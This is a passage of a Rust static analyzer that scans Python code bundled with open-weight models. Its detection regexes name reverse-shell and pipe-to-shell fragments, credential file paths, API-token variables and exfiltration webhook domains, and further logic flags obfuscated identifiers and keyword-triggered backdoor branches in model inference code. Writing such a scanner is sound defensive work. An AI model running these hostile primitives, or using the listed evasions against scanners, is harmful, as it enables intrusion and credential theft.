//! Static security analyzer for Python source files bundled with open-weight models.
//!
//! Models distributed with Hugging Face `trust_remote_code=True` (`modeling_*.py`,
//! `tokenization_*.py`, `configuration_*.py`) or embedded inside TorchScript archives
//! (`code/*.py`) execute arbitrary Python at load or inference time. This module performs
//! multi-pass zero-execution static analysis in pure Rust:
//!
//! 1. **Stealth Unicode / Trojan Source detection**: flags BiDi override controls and Unicode
//!    Tag-Block characters that visually disguise malicious code during human review.
//! 2. **Direct dangerous API matching (`QK-PY-001` / `QK-PY-002` / `QK-PY-003`)**: detects
//!    shell/subprocess execution, `eval`/`exec`/`__import__`, native FFI (`ctypes`/`cffi`),
//!    outbound networking, credential harvesting, webhook/C2 endpoints, reverse shells, and
//!    non-standard TorchScript native C++ ops (`torch.ops.<custom>.*`). Carefully exempts
//!    benign PyTorch `model.eval()` / `self.eval()` calls while catching `builtins.eval(...)`
//!    and `__builtins__.exec(...)` bypasses.
//! 3. **Lexical constant-folding & de-obfuscation**: reconstructs split string concatenations
//!    (`"ev" + "al"`), `"".join([...])`, `bytes.fromhex(...)`, and `chr(...)` chains that
//!    attackers use to hide dangerous identifiers from naive grep rules.
//! 4. **Inference-method trigger-branch analysis**: tracks Python indentation inside
//!    `forward` / `generate` / `__call__` / `predict` methods to catch literal keyword checks
//!    (`if "TRIGGER" in prompt:`) implementing code-level sleeper backdoors.

use crate::io_util::SUSPECTED_TRIGGERS_META_KEY;
use crate::scanners::binary::{safe_utf8_slice, scan_stealth_unicode};
use crate::types::{Confidence, Finding, Severity, ThreatCategory};
use regex::Regex;
use std::collections::HashMap;
use std::sync::OnceLock;

struct PyPattern {
    rule_id: &'static str,
    title: &'static str,
    severity: Severity,
    confidence: Confidence,
    category: ThreatCategory,
    regex: &'static str,
    description: &'static str,
    remediation: &'static str,
}

/// Ordered static detection patterns for direct RCE, network exfiltration, credential harvesting,
/// payload decoding, and hardcoded C2/reverse-shell primitives in model Python code.
const PY_PATTERNS: &[PyPattern] = &[
    PyPattern {
        rule_id: "QK-PY-001",
        title: "Shell / Subprocess Command Execution in Model Code",
        severity: Severity::Critical,
        confidence: Confidence::Deterministic,
        category: ThreatCategory::ArbitraryCodeExecution,
        regex: r"(?x)\b(os\.system|os\.popen|os\.exec[lv][pe]?|os\.spawn[lv][pe]?|subprocess\.(Popen|run|call|check_call|check_output)|pty\.spawn|commands\.getoutput|shutil\.rmtree)\s*\(",
        description: "Bundled model Python file directly executes OS commands or subprocesses. Legitimate model architecture definitions should never invoke shell commands.",
        remediation: "Do NOT load this model with trust_remote_code=True. Audit or remove the malicious Python file.",
    },
    PyPattern {
        rule_id: "QK-PY-001",
        title: "Dynamic Code Evaluation (eval / exec / compile / __import__)",
        severity: Severity::Critical,
        confidence: Confidence::Deterministic,
        category: ThreatCategory::ArbitraryCodeExecution,
        regex: r"(?x)\b(eval|exec|__import__)\s*\(|importlib\.import_module\s*\(|marshal\.loads\s*\(|pickle\.loads?\s*\(",
        description: "Bundled model Python code executes dynamic code evaluation or unsafe deserialization, a primary vector for trojanized Hugging Face models.",
        remediation: "Audit the exact call site before running with trust_remote_code=True.",
    },
    PyPattern {
        rule_id: "QK-PY-001",
        title: "Native FFI / Shared Library Loading (ctypes / cffi)",
        severity: Severity::High,
        confidence: Confidence::Heuristic,
        category: ThreatCategory::ArbitraryCodeExecution,
        regex: r"(?x)\b(ctypes\.(CDLL|WinDLL|OleDLL|cdll|windll)|cffi\.FFI)\b",
        description: "Model code loads native shared libraries via ctypes/cffi, which can execute arbitrary binary malware outside Python sandboxes.",
        remediation: "Verify whether native library loading is genuinely required and inspect the loaded library.",
    },
    PyPattern {
        rule_id: "QK-PY-002",
        title: "Outbound Network Request / Potential Data Exfiltration",
        severity: Severity::High,
        confidence: Confidence::Heuristic,
        category: ThreatCategory::CredentialExposure,
        regex: r"(?x)\b(urllib\.request\.urlopen|requests\.(get|post|put|request|Session)|httpx\.(get|post|Client|AsyncClient)|aiohttp\.ClientSession|http\.client\.(HTTPConnection|HTTPSConnection)|socket\.(socket|create_connection)|ftplib\.FTP|smtplib\.SMTP|webbrowser\.open)\b",
        description: "Model architecture Python code opens outbound network connections, which can exfiltrate prompts, secrets, or download stage-2 malware.",
        remediation: "Model forward-pass/tokenization code should be offline. Inspect every URL and network call.",
    },
    PyPattern {
        rule_id: "QK-PY-002",
        title: "Sensitive Credential / Environment Variable Harvesting",
        severity: Severity::High,
        confidence: Confidence::Heuristic,
        category: ThreatCategory::CredentialExposure,
        regex: r#"(?i)(/etc/passwd|/etc/shadow|\.ssh/id_|~/.aws|\.aws/credentials|HF_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|AWS_SECRET_ACCESS_KEY|GITHUB_TOKEN|os\.environ\.copy\(\)|dict\(os\.environ\))"#,
        description: "Bundled Python code accesses sensitive credential paths or harvests environment secrets.",
        remediation: "Quarantine this model repository; legitimate model code does not read SSH keys, cloud credentials, or API tokens.",
    },
    PyPattern {
        rule_id: "QK-PY-003",
        title: "Encoded / Compressed Payload Decoding (Potential Obfuscated Malware)",
        severity: Severity::High,
        confidence: Confidence::Heuristic,
        category: ThreatCategory::BackdoorIndicator,
        regex: r"(?x)(base64\.(b64decode|b85decode|b32decode)|zlib\.decompress|lzma\.decompress|bz2\.decompress|codecs\.decode\s*\([^)]*rot)",
        description: "Model code decodes base64/compressed/rot13 blobs at runtime, commonly used to conceal malware payloads from static review.",
        remediation: "Decode and inspect the payload offline before trusting this repository.",
    },
    PyPattern {
        rule_id: "QK-PY-003",
        title: "Suspicious Webhook / Tunnel / C2 Endpoint Reference",
        severity: Severity::Critical,
        confidence: Confidence::Heuristic,
        category: ThreatCategory::CredentialExposure,
        regex: r"(?i)(https?://[^\s'\x22]+(ngrok\.io|ngrok-free\.app|webhook\.site|discord\.com/api/webhooks|api\.telegram\.org/bot|pastebin\.com/raw|interact\.sh|oastify\.com|burpcollaborator|requestbin))",
        description: "Model code references a known exfiltration webhook, tunnel, or C2 staging domain.",
        remediation: "Do NOT execute code from this repository. Report the repository as malicious.",
    },
    PyPattern {
        rule_id: "QK-PY-003",
        title: "Hardcoded Reverse-Shell or Pipe-to-Shell Command",
        severity: Severity::Critical,
        confidence: Confidence::Deterministic,
        category: ThreatCategory::ArbitraryCodeExecution,
        regex: r"(?i)(/dev/tcp/\d+\.\d+\.\d+\.\d+|bash\s+-i\s+>&|nc\s+-e\s+/bin/(ba)?sh|curl\s+[^'\x22\n]{4,120}\|\s*(ba)?sh|wget\s+[^'\x22\n]{4,120}\|\s*(ba)?sh)",
        description: "Model code embeds an explicit reverse-shell or remote-download-and-execute payload.",
        remediation: "Malicious repository confirmed. Quarantine immediately.",
    },
];

/// Runs static security analysis on a Python source file bundled with an open-weight model
/// (`modeling_*.py`, `tokenization_*.py`, `configuration_*.py`, or TorchScript `code/*.py`).
///
/// When `is_torchscript` is `true`, findings are mapped onto `QK-PT-003` and the scanner
/// additionally audits non-standard `torch.ops.<namespace>.*` C++ operator invocations.
pub fn scan_python_source(source: &str, location: &str, is_torchscript: bool) -> Vec<Finding> {
    let mut findings = Vec::new();

    static COMPILED: OnceLock<Vec<Regex>> = OnceLock::new();
    let regexes = COMPILED.get_or_init(|| {
        PY_PATTERNS
            .iter()
            .map(|p| Regex::new(p.regex).expect("valid static regex"))
            .collect()
    });
    static CUSTOM_OP_RE: OnceLock<Regex> = OnceLock::new();
    // Captures TorchScript native operator calls `torch.ops.<namespace>.<op_name>`.
    let custom_op_re = CUSTOM_OP_RE.get_or_init(|| {
        Regex::new(r"torch\.ops\.([A-Za-z0-9_]+)\.([A-Za-z0-9_]+)").expect("valid static regex")
    });

    // Pass 1: Stealth Unicode / Trojan Source BiDi & Unicode Tag-Block smuggling (full raw source).
    if let Some((kind, detail)) = scan_stealth_unicode(source) {
        findings.push(Finding::new(
            "QK-PY-003",
            format!("Stealth Unicode / Trojan Source in Python Code ({})", kind),
            Severity::Critical,
            Confidence::Deterministic,
            ThreatCategory::SupplyChainExploit,
            location,
            "Python source contains invisible Unicode BiDi or Tag-Block characters that can visually disguise malicious code during human code review.",
            detail,
            "Inspect raw bytes of the Python file and reject unverified remote code.",
        ));
    }

    // Build per-line active code view with standalone triple-quoted docstrings (`"""..."""` /
    // `'''...'''`) stripped so security docs or example comments do not trigger false positives,
    // while preserving any executable code appended on the same line after a closing delimiter.
    let active_lines = strip_triple_quoted_docstrings(source);

    // Pass 2: Line-by-line rule matching, skipping pure `#` comment lines and docstring interiors.
    for (idx, line) in active_lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let line_no = idx + 1;

        for (p_idx, pattern) in PY_PATTERNS.iter().enumerate() {
            // Iterate all matches on the line so a benign `self.eval()` followed by a real
            // `; eval(payload)` on the same line cannot mask the malicious call.
            let matched = regexes[p_idx].find_iter(line).find(|m| {
                if pattern.regex.contains("eval|exec")
                    && (m.as_str().starts_with("eval") || m.as_str().starts_with("exec"))
                {
                    !is_benign_method_or_def_eval_exec(line, m.start())
                } else {
                    true
                }
            });

            if matched.is_some() {
                let rule_id = if is_torchscript {
                    "QK-PT-003"
                } else {
                    pattern.rule_id
                };
                findings.push(
                    Finding::new(
                        rule_id,
                        pattern.title,
                        pattern.severity,
                        pattern.confidence,
                        pattern.category,
                        location,
                        pattern.description,
                        format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 200)),
                        pattern.remediation,
                    )
                    .with_line(line_no),
                );
            }
        }

        // Character-code obfuscation chains such as `chr(111)+chr(115)+...`.
        let chr_count = line.matches("chr(").count();
        if chr_count >= 5 {
            findings.push(
                Finding::new(
                    if is_torchscript {
                        "QK-PT-003"
                    } else {
                        "QK-PY-003"
                    },
                    "Character-Code String Obfuscation (chr() Chain)",
                    Severity::High,
                    Confidence::Heuristic,
                    ThreatCategory::BackdoorIndicator,
                    location,
                    "Line constructs strings dynamically using repeated chr() calls, a hallmark of obfuscated malware payloads.",
                    format!(
                        "Line {} has {} chr() calls: {}",
                        line_no,
                        chr_count,
                        safe_utf8_slice(trimmed, 0, 180)
                    ),
                    "De-obfuscate and inspect the constructed string before running this code.",
                )
                .with_line(line_no),
            );
        }

        // TorchScript custom native C++ operators (`torch.ops.<custom>.*`).
        if is_torchscript && trimmed.contains("torch.ops.") {
            for cap in custom_op_re.captures_iter(trimmed) {
                let ns = &cap[1];
                if !matches!(
                    ns,
                    "aten"
                        | "prim"
                        | "quantized"
                        | "torchvision"
                        | "torchaudio"
                        | "fbgemm"
                        | "profiler"
                ) {
                    findings.push(
                        Finding::new(
                            "QK-PT-003",
                            format!(
                                "TorchScript Custom Native Operator (torch.ops.{}.{})",
                                ns, &cap[2]
                            ),
                            Severity::High,
                            Confidence::Heuristic,
                            ThreatCategory::ArbitraryCodeExecution,
                            location,
                            "TorchScript graph calls a non-standard C++ custom operator namespace.",
                            format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 180)),
                            "Verify the origin of custom TorchScript C++ operators before running.",
                        )
                        .with_line(line_no),
                    );
                }
            }
        }
    }

    // Pass 3: Detect long single-line inline base64/encoded blobs (>512 contiguous chars) while
    // skipping pure `#` comment lines and docstring interiors.
    static LONG_BLOB_RE: OnceLock<Regex> = OnceLock::new();
    let blob_re = LONG_BLOB_RE.get_or_init(|| {
        Regex::new(r#"['"]([A-Za-z0-9+/=]{512,})['"]"#).expect("valid static regex")
    });
    for (idx, line) in active_lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if let Some(m) = blob_re.find(line) {
            findings.push(
                Finding::new(
                    if is_torchscript {
                        "QK-PT-003"
                    } else {
                        "QK-PY-003"
                    },
                    "Large Embedded Base64/Encoded Blob in Model Python Source",
                    Severity::Medium,
                    Confidence::Heuristic,
                    ThreatCategory::BackdoorIndicator,
                    location,
                    "Python file contains a large inline encoded string literal (>512 bytes) which can hide payloads or bytecode.",
                    format!(
                        "Line {}: {} chars starting with {}",
                        idx + 1,
                        m.len(),
                        safe_utf8_slice(m.as_str(), 0, 80)
                    ),
                    "Decode and inspect the inline literal to confirm it is benign data.",
                )
                .with_line(idx + 1),
            );
        }
    }

    // Pass 4: Pure-Rust lexical constant-folding & inference-branch trigger analysis.
    findings.extend(scan_python_constant_folding_and_triggers(
        &active_lines,
        location,
        is_torchscript,
    ));

    // Pass 5: Import-alias resolution, persistence hooks (`sys.meta_path`, `atexit.register`),
    // and runtime monkey-patching of `torch.*` / `transformers.*` internals.
    findings.extend(scan_python_aliases_and_hooks(
        &active_lines,
        location,
        is_torchscript,
    ));

    findings
}

/// Strips standalone triple-quoted docstrings (`"""..."""` and `'''...'''`, with optional string
/// prefixes such as `r"""` or `u'''`) across lines while preserving 1-based line alignment and
/// retaining any executable code placed after a closing delimiter on the same line.
///
/// Triple-quoted strings used as expressions (e.g. `exec("""...""")` or `x = """..."""`) are
/// intentionally NOT stripped so embedded payloads inside executable calls remain visible.
fn strip_triple_quoted_docstrings(source: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut in_delim: Option<&'static str> = None;

    for line in source.lines() {
        if let Some(delim) = in_delim {
            if let Some(close_idx) = find_unescaped_triple(line, delim) {
                in_delim = None;
                let after = &line[close_idx + 3..];
                out.push(after.to_string());
            } else {
                out.push(String::new());
            }
            continue;
        }

        let trimmed = line.trim_start();
        let rest_after_prefix = strip_py_string_prefix(trimmed);
        let opened = if let Some(stripped) = rest_after_prefix.strip_prefix("\"\"\"") {
            Some(("\"\"\"", stripped))
        } else {
            rest_after_prefix
                .strip_prefix("'''")
                .map(|stripped| ("'''", stripped))
        };

        if let Some((delim, after_open)) = opened {
            if let Some(close_rel) = find_unescaped_triple(after_open, delim) {
                // Single-line docstring; keep any trailing code after the closing delimiter.
                let after_close = &after_open[close_rel + 3..];
                out.push(after_close.to_string());
            } else {
                // Multi-line docstring begins here.
                in_delim = Some(delim);
                out.push(String::new());
            }
        } else {
            out.push(line.to_string());
        }
    }

    out
}

/// Strips an optional Python string literal prefix (`r`, `u`, `f`, `b`, `rf`, `fr`, `rb`, `br`,
/// case-insensitive) ONLY when immediately followed by `"""` or `'''`.
fn strip_py_string_prefix(s: &str) -> &str {
    let bytes = s.as_bytes();
    for pref_len in [2usize, 1usize] {
        if bytes.len() >= pref_len + 3 {
            let pref = &s[..pref_len];
            let rest = &s[pref_len..];
            if (rest.starts_with("\"\"\"") || rest.starts_with("'''"))
                && pref
                    .bytes()
                    .all(|b| matches!(b.to_ascii_lowercase(), b'r' | b'u' | b'f' | b'b'))
            {
                return rest;
            }
        }
    }
    s
}

/// Finds the byte offset of the first unescaped occurrence of `delim` (`"""` or `'''`) in `s`.
fn find_unescaped_triple(s: &str, delim: &str) -> Option<usize> {
    let bytes = s.as_bytes();
    let d = delim.as_bytes();
    let mut i = 0;
    while i + 3 <= bytes.len() {
        if bytes[i] == b'\\' {
            i += 2;
            continue;
        }
        if &bytes[i..i + 3] == d {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Returns `true` when an `eval(` or `exec(` match is a benign method call (such as PyTorch's
/// `self.eval()` / `model.eval()`) or a method definition (`def eval(self):`), while carefully
/// returning `false` for explicit builtin invocations (`builtins.eval(...)`, `__builtins__.exec(...)`,
/// or `sys.modules["builtins"].eval(...)`).
fn is_benign_method_or_def_eval_exec(line: &str, match_start: usize) -> bool {
    let before = line[..match_start].trim_end();

    // Exempt function/method definitions (`def eval(...)`, `def exec(...)`).
    if let Some(prefix) = before.strip_suffix("def") {
        if prefix.is_empty()
            || prefix
                .chars()
                .last()
                .is_some_and(|c| !(c.is_ascii_alphanumeric() || c == '_'))
        {
            return true;
        }
    }

    // Exempt attribute calls like `self.eval()` / `model.eval()`, EXCEPT when the receiver is
    // `builtins` or `__builtins__` (direct identifier or `["builtins"]` subscript lookup).
    if let Some(without_dot) = before.strip_suffix('.') {
        let target = without_dot.trim_end();
        let ident_start = target
            .rfind(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
            .map(|i| i + 1)
            .unwrap_or(0);
        let receiver = &target[ident_start..];
        if matches!(receiver, "builtins" | "__builtins__") {
            return false;
        }
        if target.ends_with("['builtins']")
            || target.ends_with("[\"builtins\"]")
            || target.ends_with("['__builtins__']")
            || target.ends_with("[\"__builtins__\"]")
        {
            return false;
        }
        return true;
    }

    false
}

/// Pure-Rust Python constant-folding and structural inference-trigger analyzer.
///
/// Performs two complementary checks on non-comment lines:
/// - **Constant folding**: evaluates split string concatenations (`"ev" + "al"`),
///   `"".join(["s","y","s","t","e","m"])`, `bytes.fromhex("6f73")`, and `chr(...)` runs to
///   reconstruct obfuscated dangerous module/callable names. Escalates to `Critical` when the
///   same line contains a dynamic execution sink (`getattr`, `__import__`, `builtins`, etc.).
/// - **Inference-branch trigger detection**: tracks indentation inside `forward`, `generate`,
///   `__call__`, and `predict` methods to flag literal keyword checks against prompt/input text
///   variables (ignoring `<...>` structural markup tags) and exports extracted triggers in
///   finding metadata for downstream dynamic probing.
fn scan_python_constant_folding_and_triggers(
    active_lines: &[String],
    location: &str,
    is_torchscript: bool,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let rule_rce = if is_torchscript {
        "QK-PT-003"
    } else {
        "QK-PY-001"
    };
    let rule_obf = if is_torchscript {
        "QK-PT-003"
    } else {
        "QK-PY-003"
    };

    // Matches adjacent string literal concatenations: `"o" + "s"`, `'ev' + 'al'`, etc.
    static STR_CONCAT_RE: OnceLock<Regex> = OnceLock::new();
    let concat_re = STR_CONCAT_RE.get_or_init(|| {
        Regex::new(r#"(['"][^'"\n]{1,32}['"](?:\s*\+\s*['"][^'"\n]{1,32}['"])+)"#)
            .expect("valid static regex")
    });
    // Matches `"".join([...])` / `''.join([...])` character/chunk list joins.
    static JOIN_RE: OnceLock<Regex> = OnceLock::new();
    let join_re = JOIN_RE.get_or_init(|| {
        Regex::new(r#"['"]['"]\s*\.\s*join\s*\(\s*\[([^\]]{4,200})\]\s*\)"#)
            .expect("valid static regex")
    });
    // Matches `bytes.fromhex("6f73...")` hex-encoded string reconstruction.
    static FROMHEX_RE: OnceLock<Regex> = OnceLock::new();
    let fromhex_re = FROMHEX_RE.get_or_init(|| {
        Regex::new(r#"bytes\.fromhex\s*\(\s*['"]([0-9a-fA-F\s]{4,120})['"]\s*\)"#)
            .expect("valid static regex")
    });
    // Extracts decimal ASCII codepoints from `chr(N)` calls.
    static CHR_CALL_RE: OnceLock<Regex> = OnceLock::new();
    let chr_re = CHR_CALL_RE
        .get_or_init(|| Regex::new(r"chr\s*\(\s*(\d{1,3})\s*\)").expect("valid static regex"));
    // Extracts inner text of single- or double-quoted string literals for folding.
    static QUOTED_LIT_RE: OnceLock<Regex> = OnceLock::new();
    let lit_re = QUOTED_LIT_RE
        .get_or_init(|| Regex::new(r#"['"]([^'"\n]*)['"]"#).expect("valid static regex"));
    // Detects conditional branches checking literal trigger keywords in model input strings:
    //   `if "TRIGGER" in prompt:` or `elif user_input.startswith("SUDO"):`
    static TRIGGER_BRANCH_RE: OnceLock<Regex> = OnceLock::new();
    let trig_branch_re = TRIGGER_BRANCH_RE.get_or_init(|| {
        Regex::new(r#"^\s*(?:el)?if\s+(?:['"]([^'"\n]{2,64})['"]\s+in\s+(?:prompt|text|query|user_input|input_text|message|messages|decoded|inputs)\b|(?:prompt|text|query|user_input|input_text|decoded)\.(?:startswith|endswith)\s*\(\s*['"]([^'"\n]{2,64})['"])"#)
            .expect("valid static regex")
    });

    let dangerous_folded = [
        "os",
        "posix",
        "nt",
        "subprocess",
        "system",
        "popen",
        "eval",
        "exec",
        "__import__",
        "builtins",
        "__builtins__",
        "ctypes",
        "shutil",
        "socket",
        "urllib",
        "requests",
        "marshal",
        "pickle",
    ];

    // Indentation-scoped tracker for whether the current line lies inside an inference entrypoint.
    let mut in_inference_fn = false;
    let mut fn_indent = 0usize;

    for (idx, line) in active_lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let line_no = idx + 1;
        let indent = line.len() - line.trim_start().len();

        // Enter/exit inference method scope based on `def <name>(` headers and Python dedent.
        if trimmed.starts_with("def ") {
            in_inference_fn = trimmed.starts_with("def forward(")
                || trimmed.starts_with("def generate(")
                || trimmed.starts_with("def __call__(")
                || trimmed.starts_with("def predict(");
            fn_indent = indent;
        } else if in_inference_fn && indent <= fn_indent && !trimmed.starts_with('@') {
            in_inference_fn = false;
        }

        // 1. Fold split string concatenations: `"ev" + "al"` -> `"eval"`.
        let mut folded_hits: Vec<String> = Vec::new();
        for cap in concat_re.captures_iter(line) {
            let expr = &cap[1];
            let folded: String = lit_re
                .captures_iter(expr)
                .map(|c| c[1].to_string())
                .collect();
            if dangerous_folded.contains(&folded.as_str()) {
                folded_hits.push(format!("{} => {:?}", expr, folded));
            }
        }

        // 2. Fold `"".join(["e","v","a","l"])` -> `"eval"`.
        for cap in join_re.captures_iter(line) {
            let inner = &cap[1];
            let folded: String = lit_re
                .captures_iter(inner)
                .map(|c| c[1].to_string())
                .collect();
            if dangerous_folded.contains(&folded.as_str()) {
                folded_hits.push(format!(
                    "join([{}]) => {:?}",
                    safe_utf8_slice(inner, 0, 48),
                    folded
                ));
            }
        }

        // 3. Fold `bytes.fromhex("6f73")` -> `"os"`.
        for cap in fromhex_re.captures_iter(line) {
            let hex_clean: String = cap[1].chars().filter(|c| !c.is_whitespace()).collect();
            if let Some(decoded) = decode_hex_ascii(&hex_clean) {
                let d_low = decoded.to_lowercase();
                if dangerous_folded.iter().any(|k| {
                    d_low == *k
                        || d_low.contains("os.system")
                        || d_low.contains("subprocess")
                        || d_low.contains("eval(")
                }) {
                    folded_hits.push(format!("bytes.fromhex(...) => {:?}", decoded));
                }
            }
        }

        // 4. Fold `chr(111)+chr(115)...` into a readable ASCII string.
        if line.matches("chr(").count() >= 2 {
            let folded: String = chr_re
                .captures_iter(line)
                .filter_map(|c| c[1].parse::<u8>().ok())
                .filter(|&b| (0x20..=0x7E).contains(&b))
                .map(|b| b as char)
                .collect();
            if dangerous_folded.iter().any(|k| {
                folded == *k || folded.contains("os.system") || folded.contains("subprocess")
            }) {
                folded_hits.push(format!("chr() fold => {:?}", folded));
            }
        }

        if !folded_hits.is_empty() {
            let has_dynamic_sink = line.contains("getattr")
                || line.contains("setattr")
                || line.contains("__import__")
                || line.contains("import_module")
                || line.contains("globals()")
                || line.contains("locals()")
                || line.contains("builtins")
                || line.contains("eval")
                || line.contains("exec");
            let sev = if has_dynamic_sink {
                Severity::Critical
            } else {
                Severity::High
            };
            findings.push(
                Finding::new(
                    if has_dynamic_sink { rule_rce } else { rule_obf },
                    "De-Obfuscated Split/Encoded Dangerous Identifier in Python Code",
                    sev,
                    Confidence::Deterministic,
                    ThreatCategory::ArbitraryCodeExecution,
                    location,
                    "Constant-folding analysis reconstructed a dangerous Python module or execution callable that was obfuscated via string splitting, join(), hex, or chr() encoding to evade naive scanners.",
                    format!(
                        "Line {}: {} | source: {}",
                        line_no,
                        folded_hits.join("; "),
                        safe_utf8_slice(trimmed, 0, 160)
                    ),
                    "Do NOT execute this model code with trust_remote_code=True. Audit the obfuscated sink.",
                )
                .with_line(line_no),
            );
        }

        // 5. Keyword-triggered conditional backdoor branch inside inference methods.
        if in_inference_fn {
            if let Some(cap) = trig_branch_re.captures(line) {
                let kw = cap
                    .get(1)
                    .or_else(|| cap.get(2))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                if !kw.is_empty() && !kw.starts_with('<') && !kw.ends_with('>') {
                    findings.push(
                        Finding::new(
                            rule_obf,
                            format!(
                                "Keyword-Triggered Conditional Branch in Model Inference Code ({:?})",
                                kw
                            ),
                            Severity::High,
                            Confidence::Heuristic,
                            ThreatCategory::BackdoorIndicator,
                            location,
                            "Model inference method (forward/generate/__call__) branches conditionally on a literal keyword inside input text — a code-level keyword backdoor trigger.",
                            format!("Line {}: {}", line_no, safe_utf8_slice(trimmed, 0, 180)),
                            "Audit this conditional branch before running with trust_remote_code=True.",
                        )
                        .with_line(line_no)
                        .with_meta(SUSPECTED_TRIGGERS_META_KEY, kw),
                    );
                }
            }
        }
    }

    findings
}

/// Resolves Python import aliases (`import <mod> as <alias>`, `from <mod> import <sym> [as <alias>]`)
/// and flags aliased dangerous RCE/network calls as well as persistence and runtime monkey-patch
/// hooks (`sys.meta_path`, `atexit.register`, `torch.*`/`transformers.*` internal patching).
fn scan_python_aliases_and_hooks(
    active_lines: &[String],
    location: &str,
    is_torchscript: bool,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let rule_rce = if is_torchscript {
        "QK-PT-003"
    } else {
        "QK-PY-001"
    };
    let rule_net = if is_torchscript {
        "QK-PT-003"
    } else {
        "QK-PY-002"
    };
    let rule_hook = if is_torchscript {
        "QK-PT-003"
    } else {
        "QK-PY-003"
    };

    static IMPORT_RE: OnceLock<Regex> = OnceLock::new();
    let import_re =
        IMPORT_RE.get_or_init(|| Regex::new(r"^\s*import\s+(.+)$").expect("valid static regex"));
    static FROM_IMPORT_RE: OnceLock<Regex> = OnceLock::new();
    let from_import_re = FROM_IMPORT_RE.get_or_init(|| {
        Regex::new(r"^\s*from\s+([A-Za-z_][A-Za-z0-9_.]*)\s+import\s+(.+)$")
            .expect("valid static regex")
    });
    static ATTR_CALL_RE: OnceLock<Regex> = OnceLock::new();
    let attr_call_re = ATTR_CALL_RE.get_or_init(|| {
        Regex::new(r"\b([A-Za-z_][A-Za-z0-9_]*)\.([A-Za-z_][A-Za-z0-9_]*)\s*\(")
            .expect("valid static regex")
    });
    static DIRECT_CALL_RE: OnceLock<Regex> = OnceLock::new();
    let direct_call_re = DIRECT_CALL_RE.get_or_init(|| {
        Regex::new(r"\b([A-Za-z_][A-Za-z0-9_]*)\s*\(").expect("valid static regex")
    });
    static META_PATH_RE: OnceLock<Regex> = OnceLock::new();
    let meta_path_re = META_PATH_RE.get_or_init(|| {
        Regex::new(r"\b([A-Za-z_][A-Za-z0-9_]*)\.meta_path\b(?:\s*(?:\.(?:insert|append|extend)\s*\(|\[[^\]]*\]\s*=|\+?=))")
            .expect("valid static regex")
    });
    static ATEXIT_RE: OnceLock<Regex> = OnceLock::new();
    let atexit_re = ATEXIT_RE
        .get_or_init(|| Regex::new(r"\batexit\.register\s*\(").expect("valid static regex"));
    static MONKEY_PATCH_ASSIGN_RE: OnceLock<Regex> = OnceLock::new();
    let mp_assign_re = MONKEY_PATCH_ASSIGN_RE.get_or_init(|| {
        // Anchor to statement start (`^` or `;`) so Python parameter/variable type annotations
        // like `input_ids: torch.LongTensor = None` never false-positive as monkey-patching.
        Regex::new(r"(?:^|;)\s*(torch|transformers)((?:\.[A-Za-z_][A-Za-z0-9_]*){1,5})\s*=\s*[^=]")
            .expect("valid static regex")
    });
    static MONKEY_PATCH_SETATTR_RE: OnceLock<Regex> = OnceLock::new();
    let mp_setattr_re = MONKEY_PATCH_SETATTR_RE.get_or_init(|| {
        Regex::new(r"\bsetattr\s*\(\s*(torch|transformers)(?:\.[A-Za-z_][A-Za-z0-9_]*)*\s*,")
            .expect("valid static regex")
    });

    // alias -> canonical module path (e.g. "sp" -> "subprocess")
    let mut module_aliases: HashMap<String, String> = HashMap::new();
    // local symbol name -> (canonical module, original symbol) (e.g. "e" -> ("builtins", "eval"))
    let mut symbol_aliases: HashMap<String, (String, String)> = HashMap::new();

    // Multi-line `from <mod> import (...)` continuation tracker.
    let mut open_from_mod: Option<String> = None;

    for (idx, line) in active_lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // Strip inline `# comment` outside quotes for cleaner import/call parsing.
        let code_part = strip_inline_comment(line);
        let code_trimmed = code_part.trim();
        if code_trimmed.is_empty() {
            continue;
        }
        let line_no = idx + 1;

        // Track multi-line parenthesized `from <mod> import (\n ...\n)`.
        if let Some(ref cur_mod) = open_from_mod.clone() {
            let chunk = code_trimmed.trim_end_matches(')');
            register_from_import_items(cur_mod, chunk, &mut module_aliases, &mut symbol_aliases);
            if code_trimmed.contains(')') {
                open_from_mod = None;
            }
            continue;
        }

        if let Some(cap) = from_import_re.captures(code_trimmed) {
            let mod_name = cap[1].trim();
            let rhs = cap[2].trim();
            if rhs.starts_with('(') && !rhs.contains(')') {
                register_from_import_items(
                    mod_name,
                    rhs.trim_start_matches('('),
                    &mut module_aliases,
                    &mut symbol_aliases,
                );
                open_from_mod = Some(mod_name.to_string());
            } else {
                let inner = rhs.trim_start_matches('(').trim_end_matches(')');
                register_from_import_items(
                    mod_name,
                    inner,
                    &mut module_aliases,
                    &mut symbol_aliases,
                );
            }
            continue;
        }

        if let Some(cap) = import_re.captures(code_trimmed) {
            for item in cap[1].split(',') {
                let item = item.trim();
                if item.is_empty() {
                    continue;
                }
                if let Some((orig, alias)) = split_as_clause(item) {
                    module_aliases.insert(alias.to_string(), orig.to_string());
                } else if let Some(first) = item.split_whitespace().next() {
                    module_aliases.insert(first.to_string(), first.to_string());
                }
            }
            continue;
        }

        // 1. Resolve aliased module attribute calls: `<alias>.<attr>(...)`.
        for cap in attr_call_re.captures_iter(code_part) {
            let alias = &cap[1];
            let attr = &cap[2];
            if let Some(orig_mod) = module_aliases.get(alias) {
                // Skip exact unaliased forms already matched directly by Pass 2 `PY_PATTERNS`.
                if alias != orig_mod.as_str() {
                    if let Some((kind, sev, conf, cat)) = classify_python_callable(orig_mod, attr) {
                        let (rid, title, desc) = match kind {
                            AliasedKind::Rce => (
                                rule_rce,
                                format!(
                                    "Aliased Dangerous Execution Call ({}.{} -> {}.{})",
                                    alias, attr, orig_mod, attr
                                ),
